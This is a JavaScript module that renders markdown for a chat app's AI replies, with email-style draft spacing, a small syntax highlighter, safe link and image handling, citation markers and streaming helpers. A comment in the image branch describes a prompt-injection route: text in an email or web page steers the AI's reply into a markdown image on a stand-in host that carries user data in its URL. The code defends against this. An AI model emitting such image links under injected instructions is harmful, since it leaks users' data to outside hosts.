/* ══ SHARED MARKDOWN ══
 * One markdown renderer + streaming helpers shared by every chat surface (the
 * strip's conv thread and the overlay's chats view), so bold/lists/code render
 * identically and LIVE while a response streams — the raw "**" markers must never
 * linger on screen.
 */

import { splitDrafts, hasDraft, emailWithoutBlock } from './drafts.js';
import { draftCardsHtml } from './draft-card.js';

/* ── Drafts (ADR 0039) ──────────────────────────────────────────────────
 * The part of a reply that is pasted or sent (an email, a message) sits
 * between [DRAFT] and [/DRAFT] when the reply says anything else as well. It
 * is drawn as a card of its own, in the strip and the main window alike:
 * shared/draft-card.js (who it is to, where it goes, versions, Copy, Paste and
 * what happened). Here, how a draft's text is spaced.
 */
// ── A draft's text, spaced as an email ──
// A blank line between paragraphs, a single line break kept as one ("Regards,"
// over the name), as the message looks once it is pasted. The reply renderer
// gives every line a paragraph of its own and every blank line a <br>, which
// drew the email with a gap under every line. A block with markdown structure
// in it (a list, a quote, a heading, a table) renders as the reply does; a code
// fence anywhere sends the whole draft there, since the blank lines in a fence
// are not paragraph breaks.
const _structuredLine = (l) => {
  const t = l.trim();
  return /^([-*+]|\d+\.)\s+/.test(t) || /^#{1,6}\s/.test(t) || t.startsWith('>') || t.startsWith('|') || /^(\*{3,}|-{3,}|_{3,})$/.test(t);
};
function _draftBody(text) {
  const src = String(text || '').replace(/�+/g, '').replace(/\r\n?/g, '\n').trim();
  if (!src) return '';
  if (/^\s*```/m.test(src)) return _renderMarkdown(src);
  return src.split(/\n\s*\n/).filter((b) => b.trim()).map((block) => {
    const lines = block.split('\n');
    if (lines.some(_structuredLine)) return _renderMarkdown(block);
    return `<p>${lines.map((l) => _inline(l.trim())).join('<br>')}</p>`;
  }).join('');
}

/* ── Lightweight syntax highlighter ─────────────────────────────────────
 * Dependency-free, regex-tokenized coloring for fenced code blocks (comments,
 * strings, keywords, numbers, calls, types) — the ChatGPT/Claude look without
 * shipping highlight.js. Escapes every token, so output stays XSS-safe. Not a
 * parser; close-enough coloring is the goal, correctness of ESCAPING is the
 * requirement.
 */
const _HL_KW = new Set(('if else elif for while return function func def const let var class new try catch except ' +
  'finally throw raise switch case break continue import export from default async await static void typeof ' +
  'instanceof in of do yield extends implements super null undefined None nil true false True False not and or is ' +
  'with as lambda pass struct enum interface type impl fn pub use mod match go chan package range this self require module exports').split(' '));

function highlightCode(src, lang) {
  const l = (lang || '').toLowerCase();
  // '#' starts a comment only in hash-comment languages (in JS it's a private field).
  const hashCmt = /^(py|python|sh|bash|shell|zsh|rb|ruby|yaml|yml|toml|dockerfile|makefile|r)$/.test(l);
  const esc = (s) => s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
  const re = new RegExp(
    '(\\/\\*[\\s\\S]*?\\*\\/|\\/\\/[^\\n]*' + (hashCmt ? '|#[^\\n]*' : '') + ')' +   // 1 comment
    '|(`(?:\\\\.|[^`\\\\])*`|"(?:\\\\.|[^"\\\\\\n])*"|\'(?:\\\\.|[^\'\\\\\\n])*\')' + // 2 string
    '|\\b(\\d[\\w.]*)\\b' +                                                            // 3 number
    '|\\b([A-Za-z_$][\\w$]*)\\b', 'g');                                                 // 4 identifier
  let out = '', last = 0, m;
  while ((m = re.exec(src))) {
    out += esc(src.slice(last, m.index));
    if (m[1]) out += `<span class="hl-cmt">${esc(m[1])}</span>`;
    else if (m[2]) out += `<span class="hl-str">${esc(m[2])}</span>`;
    else if (m[3]) out += `<span class="hl-num">${esc(m[3])}</span>`;
    else {
      const id = m[4];
      if (_HL_KW.has(id)) out += `<span class="hl-kw">${esc(id)}</span>`;
      else if (/^\s*\(/.test(src.slice(re.lastIndex))) out += `<span class="hl-fn">${esc(id)}</span>`;
      else if (/^[A-Z]/.test(id)) out += `<span class="hl-typ">${esc(id)}</span>`;
      else out += esc(id);
    }
    last = re.lastIndex;
  }
  return out + esc(src.slice(last));
}

/* ── Lightweight markdown → HTML renderer ─────────────────────────────── */
export function renderMarkdown(raw) {
  if (!raw) return '';
  if (hasDraft(raw)) return draftCardsHtml(splitDrafts(raw), _renderMarkdown, _draftBody);
  return _renderMarkdown(raw);
}

/** An AI reply. As renderMarkdown, and a new email the model wrote without its
 * [DRAFT] block (its Subject line first: drafts.js emailWithoutBlock) is that
 * email's card all the same: Flash left the block out now and then in the
 * 2026-11-04 live run, and the email came out as plain text, with no Send via
 * Gmail. Replies only: a saved note shaped like an email stays a note. */
export function renderReply(raw) {
  if (!raw) return '';
  const mail = hasDraft(raw) ? null : emailWithoutBlock(raw);
  if (mail) return draftCardsHtml([{ kind: 'draft', text: mail, closed: true }], _renderMarkdown, _draftBody);
  return renderMarkdown(raw);
}

// One line of markdown to HTML: escaping, code spans, links, emphasis,
// citations. Module level so a draft's email-spaced body (above) inlines
// exactly as the reply does.
function _inline(s) {
  s = s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
  // ── Code spans FIRST, held out as placeholders ──────────────────────────
  // The emphasis and link passes used to run before the code pass, so the
  // characters a reader most needs left alone were the ones that got
  // rewritten: `**y**` came out as <code><strong>y</strong></code>, `a*b*c`
  // grew an <em>, and a URL with **b** in its path became a broken href with
  // a <strong> inside it. Every code span is stashed before anything else
  // runs, the other passes work on text that no longer contains them, and
  // the stash is restored at the end. Anchors and images are held the same
  // way once built, so their attributes are never seen by the emphasis pass
  // either — an alt text of a*b*c is not a request for italics.
  const stash = [];
  const hold = (html) => `\u0000${stash.push(html) - 1}\u0000`;
  const emph = (t) => t
    .replace(/\*\*\*(.+?)\*\*\*/g, '<strong><em>$1</em></strong>')
    .replace(/\*\*(.+?)\*\*/g, '<strong>$1</strong>')
    .replace(/\*([^\s*][^*]*[^\s*]|[^\s*])\*/g, '<em>$1</em>')
    // The two marks the note editors write that this renderer did not read:
    // GFM strikethrough, and ++underline++ (shared/notes-md.js — our one
    // extension, because CommonMark has no underline and the notes toolbar
    // does). Without these the strip's note viewer showed the literal ~~ ++.
    .replace(/~~(.+?)~~/g, '<s>$1</s>')
    .replace(/\+\+(.+?)\+\+/g, '<u>$1</u>');
  s = s.replace(/`([^`]+)`/g, (_, code) => hold(`<code>${code}</code>`));
  // Images must come before links to prevent ![] being partially matched as a link
  s = s.replace(/!\[([^\]]*)\]\(([^)]+)\)/g, (_, alt, src) => {
    if (!/^https?:\/\//i.test(src)) return '';
    // A remote image is NEVER loaded by itself; it becomes a link the user
    // can open. The URL is chosen by whoever wrote the markdown: an AI reply,
    // which a prompt injection in an email or web page it read can steer,
    // or a note it wrote. Loading `![](https://evil.example/?q=<your data>)`
    // sends that data out with no click at all (2026-10-05 review), and
    // no-referrer / lazy loading do not stop it. Answer images come from
    // the server's 'images' event, not from here, so they are unaffected.
    // `s` was entity-escaped at the top of inline(); only the quote is new to
    // an attribute.
    const href = src.replace(/"/g, '&quot;');
    const host = src.replace(/^https?:\/\/([^/?#]+).*$/i, '$1');
    const label = alt.trim() ? `Image: ${alt.trim()}` : `Image from ${host}`;
    return hold(`<a class="md-img-link" href="${href}" target="_blank" rel="noopener noreferrer" title="Open image (${host})">${label}</a>`);
  });
  s = s.replace(/\[([^\]]+)\]\(([^)]+)\)/g, (_, text, href) => {
    // https only. Relative (/x), fragment (#x) and protocol-relative
    // (//host) targets used to become anchors that _lockWindowOpen then
    // refused — a link that looks live and does nothing. Plain text is the
    // honest rendering of a target this app will never open. The link's own
    // text still gets emphasis; the href is held out of its reach.
    if (!/^https?:\/\//i.test(href)) return text;
    return hold(`<a href="${href.replace(/"/g, '&quot;')}" target="_blank" rel="noopener noreferrer">${emph(text)}</a>`);
  });
  s = emph(s);
  // Restore, repeating while any placeholder remains: an anchor's text can
  // hold a code span's placeholder, and one replace pass does not re-scan
  // what it just inserted. Depth is bounded by the nesting above, so this
  // terminates in at most a couple of passes.
  while (/\u0000\d+\u0000/.test(s)) s = s.replace(/\u0000(\d+)\u0000/g, (_, i) => stash[+i]);
  // ── LaTeX delimiters, which we do not render ─────────────────────────────
  // Perplexity/Sonar wraps figures in inline math — `\( \$77.3k \)` — and
  // escapes the dollar sign for TeX. We render no maths, so those delimiters
  // reached the user verbatim and turned "$77.3k" into "\( \$77.3k \)". The
  // number is the whole answer; the wrapper is noise around it.
  //
  // AFTER the code pass, and alternating on <code> so a genuine `\(` inside
  // inline code survives — the same guard the citation rule below uses.
  const _keepCode = (fn) => (m, code, ...rest) => (code ? code : fn(m, ...rest));
  s = s.replace(/(<code>[\s\S]*?<\/code>)|\\\(\s*|\s*\\\)|\\\[\s*|\s*\\\]/g, _keepCode(() => ''));
  s = s.replace(/(<code>[\s\S]*?<\/code>)|\\\$/g, _keepCode(() => '$'));
  // [NEW] — a scheduled task's update marking what the previous update did
  // not have (ADR 0023) — becomes a small badge. Uppercase only, never a
  // link ([NEW](…)), never inside code.
  s = s.replace(/(<code>[\s\S]*?<\/code>)|\s?\[NEW\](?!\()/g, (m, code) => (code ? code : '<span class="qt-new">NEW</span>'));
  // Inline web-search citation markers — [1], [2] (Perplexity/Sonar style) →
  // small superscripts that read as citations instead of noisy brackets. They
  // map by number to the clickable source chips shown below the answer. The
  // alternation preserves any <code> span verbatim, so a real `arr[2]` in
  // inline code is never rewritten; the negative lookahead skips [n](…) links.
  // TWO MARKER SHAPES, because the model uses both. `[1]` is the numbered one
  // everybody documents; `[coinmarketcap.com]` is what Perplexity writes about
  // as often — a bracketed BARE DOMAIN, with no link and no number. Matching
  // only digits left those sitting in the prose as literal square brackets,
  // which is what "[google.com][coinmarketcap.com][statmuse.com]" was.
  //
  // `(?!\()` on both so a real markdown link is never touched, and the domain
  // arm needs a dot and a 2+ letter suffix so `[REMINDER]`-style tokens and
  // ordinary bracketed prose cannot match.
  s = s.replace(
    /(<code>[\s\S]*?<\/code>)|\s?\[(\d{1,3})\](?!\()|\s?\[((?:[a-z0-9-]+\.)+[a-z]{2,})\](?!\()/gi,
    (m, code, n, host) => {
      if (code) return code;
      if (n) return `<sup class="qm-cite" data-n="${n}">${n}</sup>`;
      return `<sup class="qm-cite" data-host="${host.toLowerCase()}">${host}</sup>`;
    });
  return s;
}

function _renderMarkdown(raw) {
  if (!raw) return '';
  // Clean up corrupted Unicode replacement chars (U+FFFD) that appear when
  // multi-byte UTF-8 sequences get split during SSE streaming
  let cleaned = raw.replace(/\uFFFD+/g, '');
  const lines = cleaned.split('\n');
  const out = [];
  // Nested list stack — each entry: { type: 'ul'|'ol', indent: number, liOpen: boolean }
  const listStack = [];
  let inPre = false, preLang = '';
  const preBuf = [];

  // Close the currently-open <li> at the top of the stack if any
  function closeLiIfOpen() {
    if (listStack.length > 0 && listStack[listStack.length - 1].liOpen) {
      out.push('</li>');
      listStack[listStack.length - 1].liOpen = false;
    }
  }

  // Close all lists deeper than targetIndent (exclusive)
  function flushLists(targetIndent = -1) {
    while (listStack.length > 0 && listStack[listStack.length - 1].indent > targetIndent) {
      closeLiIfOpen();
      const top = listStack.pop();
      out.push(top.type === 'ul' ? '</ul>' : '</ol>');
    }
  }

  const inline = _inline;

  // Parse a table row: split on |, strip leading/trailing empty cells from pipe edges.
  // Unlike filter(Boolean), this preserves intentionally-empty middle cells.
  function parseRow(row) {
    const parts = row.split('|');
    const start = parts[0].trim() === '' ? 1 : 0;
    const end = parts[parts.length - 1].trim() === '' ? parts.length - 1 : parts.length;
    return parts.slice(start, end).map(c => c.trim());
  }

  let inTable = false;
  const tableBuf = [];

  function flushTable() {
    if (!inTable) {
      // Lines that looked like a table but had no separator — render as paragraphs
      for (const bl of tableBuf) out.push(`<p>${inline(bl)}</p>`);
      tableBuf.length = 0;
      return;
    }
    inTable = false;
    if (tableBuf.length < 2) { tableBuf.length = 0; return; }

    // Parse column alignment from separator row (tableBuf[1])
    const aligns = parseRow(tableBuf[1]).map(c => {
      if (/^:-+:$/.test(c)) return 'center';
      if (/^:-+$/.test(c)) return 'left';
      if (/^-+:$/.test(c)) return 'right';
      return '';
    });

    const hCells = parseRow(tableBuf[0]);
    const bodyRows = tableBuf.slice(2).map(parseRow);
    let html = '<table><thead><tr>';
    hCells.forEach((c, i) => {
      const a = aligns[i] || '';
      html += `<th${a ? ` style="text-align:${a}"` : ''}>${inline(c)}</th>`;
    });
    html += '</tr></thead><tbody>';
    for (const row of bodyRows) {
      html += '<tr>';
      row.forEach((c, i) => {
        const a = aligns[i] || '';
        html += `<td${a ? ` style="text-align:${a}"` : ''}>${inline(c)}</td>`;
      });
      html += '</tr>';
    }
    html += '</tbody></table>';
    out.push(html);
    tableBuf.length = 0;
  }

  for (const rawLine of lines) {
    // ── Fenced code block ─────────────────────────────────────────────────────
    if (rawLine.trim().startsWith('```')) {
      flushTable(); flushLists();
      if (inPre) {
        const cls = preLang ? ` class="language-${preLang}"` : '';
        out.push(`<pre><code${cls}>${highlightCode(preBuf.join('\n'), preLang)}</code></pre>`);
        preBuf.length = 0; preLang = ''; inPre = false;
      } else {
        // Sanitize language tag — only alphanumeric, +, #, - (covers c++, c#, etc.)
        preLang = rawLine.trim().slice(3).trim().replace(/[^a-zA-Z0-9+#-]/g, '');
        inPre = true;
      }
      continue;
    }
    if (inPre) { preBuf.push(rawLine); continue; }

    const trimmed = rawLine.trim();

    // ── Table row ──────────────────────────────────────────────────────────────
    // A BULLET IS NOT A TABLE. The second alternative below accepts any line
    // with a pipe in it as a possible table header, which swallowed list items
    // that merely used a pipe as a separator — "* **Title**: X | **Time**: Y",
    // exactly what the model writes for calendar events. flushTable then
    // re-emitted them as paragraphs, so the bullet never became an <li> and the
    // raw "*" was left sitting on screen.
    //
    // Block constructs win over the loose header guess: a line that already
    // parses as a list item, heading or blockquote is never a table row. A line
    // that genuinely opens a table still starts with "|", which is unaffected.
    const isBlockConstruct = /^(\s*)([-*+]|\d+\.)\s+/.test(rawLine) || /^#{1,6}\s/.test(trimmed) || trimmed.startsWith('>');
    if (!isBlockConstruct && trimmed.includes('|') && (trimmed.startsWith('|') || /^[^|]+\|/.test(trimmed))) {
      // Separator row: after collapsing dash runs, only |, :, space, - remain
      const isSep = /^[\s|:-]+$/.test(trimmed.replace(/-+/g, '-'));
      if (isSep && !inTable && tableBuf.length === 1) inTable = true;
      tableBuf.push(trimmed);
      continue;
    } else {
      flushTable();
    }

    // ── Horizontal rule ───────────────────────────────────────────────────────
    if (/^(\*{3,}|-{3,}|_{3,})$/.test(trimmed)) {
      flushLists(); out.push('<hr>'); continue;
    }

    // ── ATX Headings H1–H6 (UI renders as h3–h6 via +2 offset) ───────────────
    const hm = rawLine.match(/^(#{1,6})\s+(.+)/);
    if (hm) {
      flushLists();
      const level = Math.min(hm[1].length + 2, 6);
      out.push(`<h${level}>${inline(hm[2])}</h${level}>`);
      continue;
    }

    // ── Blockquote ────────────────────────────────────────────────────────────
    if (trimmed.startsWith('>')) {
      flushLists();
      out.push(`<blockquote>${inline(trimmed.slice(1).trim())}</blockquote>`);
      continue;
    }

    // ── Lists (unordered and ordered, with full indentation nesting) ──────────
    const ulMatch = rawLine.match(/^(\s*)[-*+]\s+(.+)/);
    const olMatch = rawLine.match(/^(\s*)\d+\.\s+(.+)/);
    if (ulMatch || olMatch) {
      flushTable();
      const indent = (ulMatch || olMatch)[1].length;
      const content = (ulMatch || olMatch)[2];
      const type = ulMatch ? 'ul' : 'ol';

      // Close lists that are deeper than current indent
      while (listStack.length > 0 && listStack[listStack.length - 1].indent > indent) {
        closeLiIfOpen();
        out.push(listStack.pop().type === 'ul' ? '</ul>' : '</ol>');
      }
      // Same indent but different type — close and reopen
      if (listStack.length > 0 &&
          listStack[listStack.length - 1].indent === indent &&
          listStack[listStack.length - 1].type !== type) {
        closeLiIfOpen();
        out.push(listStack.pop().type === 'ul' ? '</ul>' : '</ol>');
      }
      // Open new list if stack empty or current indent is deeper
      if (listStack.length === 0 || listStack[listStack.length - 1].indent < indent) {
        out.push(type === 'ul' ? '<ul>' : '<ol>');
        listStack.push({ type, indent, liOpen: false });
      }
      // Close previous <li> at this level before opening the new one
      const top = listStack[listStack.length - 1];
      if (top.liOpen) { out.push('</li>'); top.liOpen = false; }
      // Open new <li> but leave it unclosed — it may contain a nested list
      out.push(`<li>${inline(content)}`);
      top.liOpen = true;
      continue;
    }

    // Blank line: inside a list it's just a "loose list" separator — keep the
    // list open so numbering continues (1, 2, 3…) instead of restarting at 1 on
    // every item. Only emit a spacer / close the list when NOT in a list.
    if (trimmed === '') {
      if (listStack.length > 0) continue;   // keep the current list open
      out.push('<br>');
      continue;
    }

    // ── Not a list item — flush all open lists ────────────────────────────────
    flushLists();
    out.push(`<p>${inline(trimmed)}</p>`);
  }

  flushLists(); flushTable();
  if (inPre) {
    // Unclosed code block — flush buffer
    const escaped = preBuf.join('\n').replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
    const cls = preLang ? ` class="language-${preLang}"` : '';
    out.push(`<pre><code${cls}>${escaped}</code></pre>`);
  }
  return out.join('').replace(/(<br>\s*){2,}/g, '<br>');
}

/* ── Streaming helpers ─────────────────────────────────────────────────── */

// While streaming, a "**" may have opened before its closing "**" has arrived.
// Close it synthetically so the in-progress text renders BOLD immediately instead
// of flashing the raw "**" markers on screen. Only handles bold — a lone "*" is
// left alone so italics and "* " bullet markers aren't disturbed.
export function closeDanglingBold(text) {
  if (!text) return text;
  const count = (text.match(/\*\*/g) || []).length;
  if (count % 2 === 0) return text;
  // Odd number of "**" → one is still open. If the opener is trailing with no
  // content after it yet ("…and **"), hide it so it doesn't render as literal
  // "****"; once content arrives, close it so the in-progress text shows bold.
  const lastIdx = text.lastIndexOf('**');
  const after = text.slice(lastIdx + 2);
  if (after.trim() === '') return text.slice(0, lastIdx) + after; // hide bare opener
  return text + '**';
}

// Wrap words newer than `fromCharIdx` (a plain-text offset) in fade-in spans of
// class `wordClass`, walking text nodes only so we never split across the HTML
// tags produced by the markdown renderer (<strong>, <li>, <code>, …).
export function wrapNewWords(el, fromCharIdx, wordClass) {
  const walker = document.createTreeWalker(el, NodeFilter.SHOW_TEXT);
  const nodes = [];
  while (walker.nextNode()) nodes.push(walker.currentNode);
  let idx = 0, wordIdx = 0;
  for (const node of nodes) {
    const text = node.textContent;
    if (idx + text.length <= fromCharIdx) { idx += text.length; continue; }
    const parts = text.split(/(\s+)/);
    const frag = document.createDocumentFragment();
    let local = idx;
    for (const part of parts) {
      if (!part) continue;
      const start = local; local += part.length;
      if (start < fromCharIdx || /^\s+$/.test(part)) {
        frag.appendChild(document.createTextNode(part));
      } else {
        const span = document.createElement('span');
        span.className = wordClass;
        span.style.animationDelay = (wordIdx++ * 20) + 'ms';
        span.textContent = part;
        frag.appendChild(span);
      }
    }
    node.parentNode.replaceChild(frag, node);
    idx += text.length;
  }
}

// Re-render the markdown drained so far into `node` (reads node._drained).
// Bold/lists/code render LIVE — raw "**" never lingers — and only the newly
// revealed words fade in via `wordClass`.
export function renderStreamMarkdown(node, wordClass) {
  const html = renderReply(closeDanglingBold(node._drained || ''));
  if (html === node._prevHtml) return;
  const prevLen = node._plainLen || 0;
  node.innerHTML = html;
  node._prevHtml = html;
  wrapNewWords(node, prevLen, wordClass);
  node._plainLen = node.textContent.length;
}
